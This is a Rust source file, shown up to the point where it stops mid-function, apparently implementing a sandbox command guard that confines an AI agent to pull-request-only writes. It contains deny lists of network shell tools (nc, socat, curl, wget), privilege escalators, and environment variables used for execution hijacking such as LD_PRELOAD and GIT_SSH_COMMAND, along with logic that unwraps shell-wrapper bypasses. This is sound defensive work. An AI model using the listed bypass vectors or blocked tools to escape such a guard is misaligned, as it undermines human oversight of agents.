//! Typed permissioned PR-only agent tool guard (`product-plan.md §1 Rule 2, §3.3`).

use std::fs;
use std::path::{Component, Path, PathBuf};

use mf_protocol::{AgentProposalReceipt, AgentSandboxBackend, OtelGenAiSpan};
use serde::{Deserialize, Serialize};

use crate::quarantine::is_instruction_or_policy_path;
use crate::AgentError;

/// Maximum wrapper / subshell / command-substitution recursion depth before failing closed.
const MAX_COMMAND_UNWRAP_DEPTH: usize = 8;

/// Allowed prefixes for agent-proposed Git branches.
const ALLOWED_AGENT_BRANCH_PREFIXES: &[&str] = &["makefast/", "fix/", "feat/"];

/// Hard-blocked cloud, cluster, database, network, git-forge, and sandbox-escape binaries.
const FORBIDDEN_INFRA_BINARIES: &[&str] = &[
    "kubectl",
    "helm",
    "aws",
    "gcloud",
    "gsutil",
    "az",
    "pulumi",
    "argocd",
    "flux",
    "eksctl",
    "vault",
    "flyctl",
    "doctl",
    "psql",
    "mysql",
    "redis-cli",
    "curl",
    "wget",
    "ssh",
    "scp",
    "rsync",
    "sftp",
    "ftp",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "telnet",
    "gh",
    "glab",
    "sandbox-exec",
    "bwrap",
    "launchctl",
    "chroot",
    "nsenter",
    "unshare",
];

/// Hard-blocked privilege escalation wrappers.
const PRIVILEGE_ESCALATORS: &[&str] = &["sudo", "su", "doas", "pkexec", "run0", "dzdo", "pfexec"];

/// Mutating Git subcommands and network transport plumbing forbidden inside agent sandboxes.
const FORBIDDEN_GIT_SUBCOMMANDS: &[&str] = &[
    "push",
    "send-pack",
    "receive-pack",
    "http-push",
    "upload-archive",
    "remote",
    "fetch",
    "pull",
    "clone",
    "submodule",
    "merge",
    "rebase",
    "cherry-pick",
    "revert",
    "commit",
    "reset",
    "checkout",
    "switch",
    "restore",
    "branch",
    "tag",
    "update-ref",
    "symbolic-ref",
    "replace",
    "notes",
    "worktree",
    "config",
    "gc",
    "prune",
    "repack",
    "filter-branch",
    "fast-import",
    "daemon",
    "instaweb",
    "am",
    "apply",
    "clean",
    "stash",
    "bundle",
    "credential",
    "credential-cache",
    "credential-store",
    "hook",
];

/// File-mutating utilities that must never target `.git`, `.makefast`, or protected policy files.
const FILE_MUTATING_UTILITIES: &[&str] = &[
    "cp", "mv", "rm", "chmod", "chown", "chgrp", "ln", "install", "tee", "dd", "truncate",
    "touch", "mkdir", "rmdir", "unlink", "shred", "mkfifo", "mknod", "tar", "unzip", "cpio",
    "patch",
];

/// Dangerous environment variables that can hijack command execution, dynamic linking, or Git transport.
const FORBIDDEN_EXEC_ENV_KEYS: &[&str] = &[
    "GIT_SSH_COMMAND",
    "GIT_SSH",
    "GIT_EXEC_PATH",
    "GIT_EXTERNAL_DIFF",
    "GIT_ASKPASS",
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_COMMON_DIR",
    "GIT_TEMPLATE_DIR",
    "GIT_CONFIG_PARAMETERS",
    "GIT_CONFIG_COUNT",
    "SSH_ASKPASS",
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "DYLD_INSERT_LIBRARIES",
    "DYLD_LIBRARY_PATH",
    "DYLD_FRAMEWORK_PATH",
    "BASH_ENV",
    "ENV",
    "CDPATH",
    "PROMPT_COMMAND",
    "PYTHONSTARTUP",
    "NODE_OPTIONS",
    "PERL5OPT",
    "RUBYOPT",
];

/// Categorized capability boundary for an agent tool invocation.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AgentToolKind {
    ReadRepoFile,
    RunInFork,
    InspectReplayDiff,
    CommitForkBranch,
    ProposePullRequest,
    ForbiddenCloudWrite,
}

/// Authorizes an agent tool call against Makefast's PR-only write boundary:
///
/// - Hard-blocks cloud, cluster, and IaC mutation tools (`tofu apply`,
///   `terraform apply`, `kubectl`, `aws`, `gcloud`, `helm install`, direct `git push`,
///   shell/wrapper bypasses like `sh -c "git push ..."`, or any write targeting
///   `default_branch` / `"main"` / `"master"`) with [`AgentError::ForbiddenWriteBoundary`].
/// - Permits branch commits strictly onto non-default `makefast/*`, `fix/*`, or
///   `feat/*` branches and requires external output to flow through
///   [`AgentToolKind::ProposePullRequest`].
pub fn authorize_tool_call(
    tool_name: &str,
    target_branch: Option<&str>,
    default_branch: &str,
) -> Result<AgentToolKind, AgentError> {
    let trimmed = tool_name.trim();
    if trimmed.is_empty() {
        return Err(AgentError::UnauthorizedTool {
            tool: tool_name.to_string(),
            reason: "tool name must not be empty".to_string(),
        });
    }

    let lower = trimmed.to_ascii_lowercase();
    let canonical_snake = lower.replace(['-', ' '], "_");

    if is_symbolic_forbidden_tool_name(&canonical_snake) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "direct push/merge/deploy `{lower}` is hard-blocked; agents must output via ProposePullRequest"
        )));
    }

    let is_single_identifier = !trimmed.chars().any(|c| {
        c.is_ascii_whitespace()
            || matches!(
                c,
                ';' | '|' | '&' | '$' | '`' | '>' | '<' | '(' | ')' | '\'' | '"' | '\\' | '/'
            )
    });

    if is_single_identifier {
        match canonical_snake.as_str() {
            "read_repo_file" | "readrepofile" | "read_file" | "repo_read" | "list_repo_files" => {
                return Ok(AgentToolKind::ReadRepoFile);
            }
            "run_in_fork" | "runinfork" | "exec_in_fork" | "fork_exec" => {
                return Ok(AgentToolKind::RunInFork);
            }
            "inspect_replay_diff" | "inspectreplaydiff" | "replay_diff" | "tri_fork_diff" => {
                return Ok(AgentToolKind::InspectReplayDiff);
            }
            "commit_fork_branch" | "commitforkbranch" | "git_commit" | "commit_branch" => {
                let branch = target_branch.ok_or_else(|| {
                    AgentError::ForbiddenWriteBoundary(
                        "commit_fork_branch requires an explicit makefast/*, fix/*, or feat/* target branch"
                            .to_string(),
                    )
                })?;
                validate_agent_write_branch(branch, default_branch)?;
                return Ok(AgentToolKind::CommitForkBranch);
            }
            "propose_pull_request"
            | "proposepullrequest"
            | "propose_pr"
            | "open_pull_request"
            | "create_pull_request" => {
                let branch = target_branch.ok_or_else(|| {
                    AgentError::ForbiddenWriteBoundary(
                        "propose_pull_request requires an explicit makefast/*, fix/*, or feat/* target branch"
                            .to_string(),
                    )
                })?;
                validate_agent_write_branch(branch, default_branch)?;
                return Ok(AgentToolKind::ProposePullRequest);
            }
            _ => {}
        }
    }

    // Parse and validate `trimmed` through the full fail-closed shell/wrapper/command guard
    // so shell wrappers (`sh -c "git push ..."`, `env ...`, `$(...)`, etc.) and raw CLI
    // strings surface `ForbiddenWriteBoundary` immediately.
    validate_shell_command_str(trimmed)?;

    // If caller passed a protected branch with any unknown write-like tool,
    // surface ForbiddenWriteBoundary first.
    if let Some(branch) = target_branch {
        validate_agent_write_branch(branch, default_branch)?;
    }
    Err(AgentError::UnauthorizedTool {
        tool: trimmed.to_string(),
        reason: "tool is not in the permissioned PR-only agent allowlist".to_string(),
    })
}

/// Validates a command argv slice against Makefast's fail-closed PR-only command guard,
/// recursively unwrapping shells (`sh -c`, `bash -lc`, `cmd /c`, `pwsh -Command`),
/// command substitutions (`$(...)`, backticks, `<(...)`), transparent wrappers (`env`,
/// `command`, `exec`, `nice`, `nohup`, `time`, `setsid`, `stdbuf`, `timeout`, `xargs`,
/// `eval`, `busybox`), inline interpreter flags (`python3 -c`, `node -e`, `ruby -e`,
/// `perl -e`), global `git` / `tofu` / `docker` flags, and `.git` file/redirection targets.
pub fn validate_command_argv(command: &[String]) -> Result<(), AgentError> {
    if command.is_empty() || command[0].trim().is_empty() {
        return Err(AgentError::InvalidSandboxCommand(
            "verification command must contain at least one executable".to_string(),
        ));
    }
    if command.iter().any(|arg| arg.contains('\0')) {
        return Err(AgentError::ForbiddenWriteBoundary(
            "command arguments must not contain NUL bytes".to_string(),
        ));
    }
    validate_command_slice(command, 0)
}

pub(crate) fn validate_shell_command_str(raw_cmd: &str) -> Result<(), AgentError> {
    let trimmed = raw_cmd.trim();
    if trimmed.is_empty() {
        return Err(AgentError::InvalidSandboxCommand(
            "command string must not be empty".to_string(),
        ));
    }
    if trimmed.contains('\0') {
        return Err(AgentError::ForbiddenWriteBoundary(
            "command string must not contain NUL bytes".to_string(),
        ));
    }
    validate_shell_script(trimmed, &[], 0)
}

/// Constructs a verified [`AgentProposalReceipt`] after enforcing that `proposed_branch`
/// satisfies the non-default `makefast/*` / `fix/*` / `feat/*` PR-only guard.
#[allow(clippy::too_many_arguments)]
pub fn build_proposal_receipt(
    session_id: &str,
    base_commit: &str,
    proposed_branch: &str,
    default_branch: &str,
    pr_title: &str,
    pr_body: &str,
    sandbox_backend: AgentSandboxBackend,
    genai_spans: Vec<OtelGenAiSpan>,
) -> Result<AgentProposalReceipt, AgentError> {
    if session_id.trim().is_empty() {
        return Err(AgentError::InvalidBasePolicy(
            "session_id must not be empty".to_string(),
        ));
    }
    authorize_tool_call("commit_fork_branch", Some(proposed_branch), default_branch)?;
    authorize_tool_call(
        "propose_pull_request",
        Some(proposed_branch),
        default_branch,
    )?;

    Ok(AgentProposalReceipt {
        session_id: session_id.trim().to_string(),
        base_commit: base_commit.trim().to_string(),
        proposed_branch: strip_refs_heads(proposed_branch.trim()).to_string(),
        pr_title: pr_title.trim().to_string(),
        pr_body: pr_body.to_string(),
        sandbox_backend,
        network_denied: true,
        cloud_write_blocked: true,
        genai_spans,
    })
}

fn is_symbolic_forbidden_tool_name(canonical_snake: &str) -> bool {
    matches!(
        canonical_snake,
        "forbidden_cloud_write"
            | "forbiddencloudwrite"
            | "cloud_write"
            | "deploy_production"
            | "merge_pull_request"
            | "merge_pr"
            | "gh_pr_merge"
            | "git_push"
            | "push_branch"
            | "docker_push"
    )
}

// ---------------------------------------------------------------------------
// Recursive Command, Wrapper, Shell, and Inline-Interpreter Guard
// ---------------------------------------------------------------------------

fn validate_command_slice(cmd: &[String], depth: usize) -> Result<(), AgentError> {
    if depth > MAX_COMMAND_UNWRAP_DEPTH {
        return Err(AgentError::ForbiddenWriteBoundary(
            "command wrapper or subshell nesting depth exceeded maximum allowed limit".to_string(),
        ));
    }

    if cmd.is_empty() {
        return Ok(());
    }

    let raw_prog = cmd[0].trim();
    if raw_prog.is_empty() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "command executable token must not be empty".to_string(),
        ));
    }

    if references_protected_repo_target(raw_prog) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "executing protected repository path `{raw_prog}` is forbidden"
        )));
    }

    let basename = raw_prog
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(raw_prog)
        .to_ascii_lowercase();
    let prog = basename.strip_suffix(".exe").unwrap_or(&basename);

    // 1. Immediate privilege escalator rejection
    if PRIVILEGE_ESCALATORS.contains(&prog) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "privilege escalation wrapper `{prog}` is hard-blocked inside the Makefast agent harness"
        )));
    }

    // 2. Hard-blocked cloud, cluster, DB, network, forge, and sandbox binaries
    if FORBIDDEN_INFRA_BINARIES.contains(&prog) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "cloud/cluster/network CLI `{prog}` is hard-blocked inside the Makefast agent harness"
        )));
    }

    // 3. Transparent command wrappers
    match prog {
        "env" => return validate_env_wrapper(&cmd[1..], depth),
        "command" => return validate_command_builtin(&cmd[1..], depth),
        "builtin" => {
            let rest = cmd[1..]
                .strip_prefix(&["--".to_string()][..])
                .unwrap_or(&cmd[1..]);
            if !rest.is_empty() {
                return validate_command_slice(rest, depth + 1);
            }
            return Ok(());
        }
        "exec" => return validate_exec_wrapper(&cmd[1..], depth),
        "nice" => return validate_nice_wrapper(&cmd[1..], depth),
        "nohup" => return validate_nohup_wrapper(&cmd[1..], depth),
        "setsid" => return validate_setsid_wrapper(&cmd[1..], depth),
        "time" => return validate_time_wrapper(&cmd[1..], depth),
        "stdbuf" => return validate_stdbuf_wrapper(&cmd[1..], depth),
        "timeout" => return validate_timeout_wrapper(&cmd[1..], depth),
        "xargs" => return validate_xargs_wrapper(&cmd[1..], depth),
        "eval" => {
            let rest = cmd[1..]
                .strip_prefix(&["--".to_string()][..])
                .unwrap_or(&cmd[1..]);
            if rest.is_empty() {
                return Ok(());
            }
            let joined = rest.join(" ");
            return validate_shell_script(&joined, &[], depth + 1);
        }
        "busybox" => {
            if cmd.len() > 1 {
                return validate_command_slice(&cmd[1..], depth + 1);
            }
            return Ok(());
        }
        "." | "source" => {
            let rest = cmd[1..]
                .strip_prefix(&["--".to_string()][..])
                .unwrap_or(&cmd[1..]);
            if rest.is_empty() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "shell `source`/`.` without script path is forbidden".to_string(),
                ));
            }
            for arg in rest {
                if references_protected_repo_target(arg) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "sourcing protected path `{arg}` is forbidden"
                    )));
                }
            }
            return Ok(());
        }
        _ => {}
    }

    // 4. Shell invocations (`sh`, `bash`, `zsh`, `dash`, `ksh`, `ash`, `csh`, `tcsh`, `fish`, `cmd`, `powershell`, `pwsh`)
    if is_unix_shell(prog) {
        return validate_unix_shell_invocation(prog, &cmd[1..], depth);
    }
    if prog == "cmd" {
        return validate_windows_cmd_invocation(&cmd[1..], depth);
    }
    if matches!(prog, "powershell" | "pwsh") {
        return validate_powershell_invocation(prog, &cmd[1..], depth);
    }

    // 5. Scripting interpreters with inline code (`python*`, `node`, `deno`, `bun`, `perl`, `ruby`, `php`, `lua`)
    if is_python_binary(prog) {
        return validate_python_invocation(prog, &cmd[1..]);
    }
    if matches!(prog, "node" | "nodejs" | "deno" | "bun") {
        return validate_js_runtime_invocation(prog, &cmd[1..]);
    }
    if matches!(prog, "perl" | "ruby" | "php" | "lua" | "luajit") {
        return validate_scripting_invocation(prog, &cmd[1..]);
    }

    // 6. Git & git-* plumbing binaries
    if prog == "git" {
        return validate_git_invocation(&cmd[1..]);
    }
    if let Some(git_sub) = prog.strip_prefix("git-") {
        let mut synthetic = Vec::with_capacity(cmd.len());
        synthetic.push(git_sub.to_string());
        synthetic.extend_from_slice(&cmd[1..]);
        return validate_git_invocation(&synthetic);
    }

    // 7. IaC CLIs (`tofu`, `terraform`, `terragrunt`)
    if matches!(prog, "tofu" | "terraform" | "terragrunt") {
        return validate_iac_invocation(prog, &cmd[1..]);
    }

    // 8. Container / OCI CLIs (`docker`, `podman`, `nerdctl`, `crane`, `skopeo`, `oras`)
    if matches!(
        prog,
        "docker" | "podman" | "nerdctl" | "crane" | "skopeo" | "oras"
    ) {
        return validate_container_cli_invocation(prog, &cmd[1..]);
    }

    // 9. File-mutating utilities targeting `.git`, `.makefast`, or protected policy paths
    if FILE_MUTATING_UTILITIES.contains(&prog) || matches!(prog, "sed" | "awk") {
        for arg in &cmd[1..] {
            if references_protected_repo_target(arg) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog}` targeting protected repository path `{arg}` is forbidden"
                )));
            }
        }
    }

    Ok(())
}

fn validate_env_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut options_done = false;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if !options_done {
            if tok == "--" {
                idx += 1;
                break;
            }
            if tok == "-" || tok == "-i" || tok == "-0" || tok == "-v" {
                idx += 1;
                continue;
            }
            if matches!(tok, "--ignore-environment" | "--null" | "--debug") {
                idx += 1;
                continue;
            }
            if matches!(
                tok,
                "-u" | "--unset" | "-C" | "--chdir" | "-P" | "--alt-path" | "-a" | "--argv0"
            ) {
                let Some(val) = args.get(idx + 1) else {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`env {tok}` is missing its required argument"
                    )));
                };
                if matches!(tok, "-C" | "--chdir") && references_protected_repo_target(val) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`env {tok}` targeting protected path `{val}` is forbidden"
                    )));
                }
                idx += 2;
                continue;
            }
            if let Some(val) = tok
                .strip_prefix("--unset=")
                .or_else(|| tok.strip_prefix("--alt-path="))
                .or_else(|| tok.strip_prefix("--argv0="))
            {
                let _ = val;
                idx += 1;
                continue;
            }
            if let Some(dir) = tok.strip_prefix("--chdir=") {
                if references_protected_repo_target(dir) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`env --chdir` targeting protected path `{dir}` is forbidden"
                    )));
                }
                idx += 1;
                continue;
            }
            if tok == "-S" || tok == "--split-string" {
                let Some(split_raw) = args.get(idx + 1) else {
                    return Err(AgentError::ForbiddenWriteBoundary(
                        "`env -S` is missing split-string argument".to_string(),
                    ));
                };
                return validate_env_split_string(split_raw, &args[idx + 2..], depth);
            }
            if let Some(split_raw) = tok
                .strip_prefix("--split-string=")
                .or_else(|| tok.strip_prefix("-S"))
            {
                if !split_raw.is_empty() || tok.starts_with("--split-string=") {
                    return validate_env_split_string(split_raw, &args[idx + 1..], depth);
                }
            }
            if tok.starts_with('-') && !tok.starts_with("--") && tok.len() > 1 {
                let chars: Vec<char> = tok[1..].chars().collect();
                let mut c_idx = 0usize;
                let mut consumed_next = false;
                while c_idx < chars.len() {
                    match chars[c_idx] {
                        'i' | '0' | 'v' => c_idx += 1,
                        'u' | 'C' | 'P' | 'a' => {
                            let rest: String = chars[c_idx + 1..].iter().collect();
                            if rest.is_empty() {
                                if idx + 1 >= args.len() {
                                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                                        "`env -{}` is missing required argument",
                                        chars[c_idx]
                                    )));
                                }
                                if chars[c_idx] == 'C'
                                    && references_protected_repo_target(&args[idx + 1])
                                {
                                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                                        "`env -C` targeting protected path `{}` is forbidden",
                                        args[idx + 1]
                                    )));
                                }
                                consumed_next = true;
                            } else if chars[c_idx] == 'C'
                                && references_protected_repo_target(&rest)
                            {
                                return Err(AgentError::ForbiddenWriteBoundary(format!(
                                    "`env -C` targeting protected path `{rest}` is forbidden"
                                )));
                            }
                            break;
                        }
                        'S' => {
                            let rest: String = chars[c_idx + 1..].iter().collect();
                            if rest.is_empty() {
                                let Some(split_raw) = args.get(idx + 1) else {
                                    return Err(AgentError::ForbiddenWriteBoundary(
                                        "`env -S` is missing split-string argument".to_string(),
                                    ));
                                };
                                return validate_env_split_string(
                                    split_raw,
                                    &args[idx + 2..],
                                    depth,
                                );
                            }
                            return validate_env_split_string(&rest, &args[idx + 1..], depth);
                        }
                        other => {
                            return Err(AgentError::ForbiddenWriteBoundary(format!(
                                "unsupported `env` option `-{other}` rejected by fail-closed command guard"
                            )));
                        }
                    }
                }
                idx += if consumed_next { 2 } else { 1 };
                continue;
            }
            if tok.starts_with('-') {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "unsupported `env` option `{tok}` rejected by fail-closed command guard"
                )));
            }
            options_done = true;
        }

        if let Some((env_name, env_val)) = split_env_assignment(tok) {
            validate_env_assignment_safety(env_name, env_val)?;
            idx += 1;
            continue;
        }
        break;
    }

    if idx < args.len() {
        validate_command_slice(&args[idx..], depth + 1)
    } else {
        Ok(())
    }
}

fn validate_env_split_string(
    split_raw: &str,
    trailing_args: &[String],
    depth: usize,
) -> Result<(), AgentError> {
    let lexed = lex_shell_script(split_raw)?;
    for nested in &lexed.nested_scripts {
        validate_shell_script(nested, &[], depth + 1)?;
    }
    if lexed.segments.len() > 1 {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`env -S` containing shell control operators is forbidden".to_string(),
        ));
    }
    let mut combined = Vec::new();
    if let Some(seg) = lexed.segments.first() {
        if !seg.redirections.is_empty() || seg.has_heredoc {
            return Err(AgentError::ForbiddenWriteBoundary(
                "`env -S` containing shell redirections is forbidden".to_string(),
            ));
        }
        for w in &seg.words {
            if w.has_dynamic || w.has_unquoted_glob {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "`env -S` containing dynamic expansion or globbing is forbidden".to_string(),
                ));
            }
            combined.push(w.text.clone());
        }
    }
    combined.extend_from_slice(trailing_args);
    validate_env_wrapper(&combined, depth + 1)
}

fn validate_command_builtin(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut lookup_only = false;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok.starts_with('-') && tok.len() > 1 && !tok.starts_with("--") {
            for ch in tok[1..].chars() {
                match ch {
                    'v' | 'V' => lookup_only = true,
                    'p' => {}
                    other => {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "unsupported `command -{other}` flag rejected by command guard"
                        )));
                    }
                }
            }
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `command {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    if lookup_only || idx >= args.len() {
        return Ok(());
    }
    validate_command_slice(&args[idx..], depth + 1)
}

fn validate_exec_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok.starts_with('-') && tok.len() > 1 && !tok.starts_with("--") {
            let chars: Vec<char> = tok[1..].chars().collect();
            let mut c_idx = 0usize;
            let mut consumed_next = false;
            while c_idx < chars.len() {
                match chars[c_idx] {
                    'c' | 'l' => c_idx += 1,
                    'a' => {
                        if c_idx + 1 == chars.len() {
                            if idx + 1 >= args.len() {
                                return Err(AgentError::ForbiddenWriteBoundary(
                                    "`exec -a` is missing argv0 argument".to_string(),
                                ));
                            }
                            consumed_next = true;
                        }
                        break;
                    }
                    other => {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "unsupported `exec -{other}` flag rejected by command guard"
                        )));
                    }
                }
            }
            idx += if consumed_next { 2 } else { 1 };
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `exec {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    if idx < args.len() {
        validate_command_slice(&args[idx..], depth + 1)
    } else {
        Ok(())
    }
}

fn validate_nice_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-n" || tok == "--adjustment" {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`nice {tok}` is missing adjustment argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with("--adjustment=")
            || (tok.starts_with("-n") && tok.len() > 2)
            || is_signed_digits_flag(tok)
        {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `nice {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    if idx < args.len() {
        validate_command_slice(&args[idx..], depth + 1)
    } else {
        Ok(())
    }
}

fn is_signed_digits_flag(tok: &str) -> bool {
    let Some(rest) = tok.strip_prefix('-') else {
        return false;
    };
    let digits = rest
        .strip_prefix('-')
        .or_else(|| rest.strip_prefix('+'))
        .unwrap_or(rest);
    !digits.is_empty() && digits.bytes().all(|b| b.is_ascii_digit())
}

fn validate_nohup_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    if args.get(idx).map(String::as_str) == Some("--") {
        idx += 1;
    } else if let Some(tok) = args.get(idx) {
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `nohup {tok}` flag rejected by command guard"
            )));
        }
    }
    if idx >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`nohup` missing target command".to_string(),
        ));
    }
    validate_command_slice(&args[idx..], depth + 1)
}

fn validate_setsid_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(tok, "--ctty" | "--fork" | "--wait") {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') && tok.len() > 1 && !tok.starts_with("--") {
            if tok[1..].chars().all(|c| matches!(c, 'c' | 'f' | 'w')) {
                idx += 1;
                continue;
            }
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `setsid {tok}` flag rejected by command guard"
            )));
        }
        break;
    }
    if idx >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`setsid` missing target command".to_string(),
        ));
    }
    validate_command_slice(&args[idx..], depth + 1)
}

fn validate_time_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(
            tok,
            "-p" | "-v" | "-a" | "-q" | "--portability" | "--verbose" | "--append" | "--quiet"
        ) {
            idx += 1;
            continue;
        }
        if matches!(tok, "-f" | "--format" | "-o" | "--output") {
            let Some(val) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`time {tok}` is missing argument"
                )));
            };
            if matches!(tok, "-o" | "--output") && references_protected_repo_target(val) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`time {tok}` targeting protected path `{val}` is forbidden"
                )));
            }
            idx += 2;
            continue;
        }
        if let Some(out) = tok.strip_prefix("--output=") {
            if references_protected_repo_target(out) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`time --output` targeting protected path `{out}` is forbidden"
                )));
            }
            idx += 1;
            continue;
        }
        if tok.starts_with("--format=") {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `time {tok}` flag rejected by command guard"
            )));
        }
        break;
    }
    if idx < args.len() {
        validate_command_slice(&args[idx..], depth + 1)
    } else {
        Ok(())
    }
}

fn validate_stdbuf_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(tok, "-i" | "-o" | "-e" | "--input" | "--output" | "--error") {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`stdbuf {tok}` is missing mode argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with("-i")
            || tok.starts_with("-o")
            || tok.starts_with("-e")
            || tok.starts_with("--input=")
            || tok.starts_with("--output=")
            || tok.starts_with("--error=")
        {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `stdbuf {tok}` flag rejected by command guard"
            )));
        }
        break;
    }
    if idx >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`stdbuf` missing target command".to_string(),
        ));
    }
    validate_command_slice(&args[idx..], depth + 1)
}

fn validate_timeout_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(
            tok,
            "-v" | "--verbose" | "--preserve-status" | "--foreground"
        ) {
            idx += 1;
            continue;
        }
        if matches!(tok, "-k" | "--kill-after" | "-s" | "--signal") {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`timeout {tok}` is missing argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with("--kill-after=")
            || tok.starts_with("--signal=")
            || (tok.starts_with("-k") && tok.len() > 2)
            || (tok.starts_with("-s") && tok.len() > 2)
        {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') && tok.len() > 1 && !tok.starts_with("--") {
            let chars: Vec<char> = tok[1..].chars().collect();
            let mut c_idx = 0usize;
            let mut consumed_next = false;
            while c_idx < chars.len() {
                match chars[c_idx] {
                    'v' => c_idx += 1,
                    'k' | 's' => {
                        if c_idx + 1 == chars.len() {
                            if idx + 1 >= args.len() {
                                return Err(AgentError::ForbiddenWriteBoundary(format!(
                                    "`timeout -{}` is missing argument",
                                    chars[c_idx]
                                )));
                            }
                            consumed_next = true;
                        }
                        break;
                    }
                    other => {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "unsupported `timeout -{other}` flag rejected by command guard"
                        )));
                    }
                }
            }
            idx += if consumed_next { 2 } else { 1 };
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `timeout {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    // Skip required `<duration>` token, then validate the wrapped command!
    if idx + 1 >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "`timeout` requires both a duration and a target command".to_string(),
        ));
    }
    validate_command_slice(&args[idx + 1..], depth + 1)
}

fn validate_xargs_wrapper(args: &[String], depth: usize) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(
            tok,
            "-0" | "--null"
                | "-r"
                | "--no-run-if-empty"
                | "-t"
                | "--verbose"
                | "-p"
                | "--interactive"
                | "-x"
                | "--exit"
                | "-o"
                | "--open-tty"
        ) {
            idx += 1;
            continue;
        }
        if matches!(
            tok,
            "-n" | "--max-args"
                | "-L"
                | "--max-lines"
                | "-P"
                | "--max-procs"
                | "-I"
                | "-J"
                | "-s"
                | "--max-chars"
                | "-d"
                | "--delimiter"
                | "-E"
                | "--eof"
                | "-a"
                | "--arg-file"
                | "--process-slot-var"
        ) {
            let Some(val) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`xargs {tok}` is missing argument"
                )));
            };
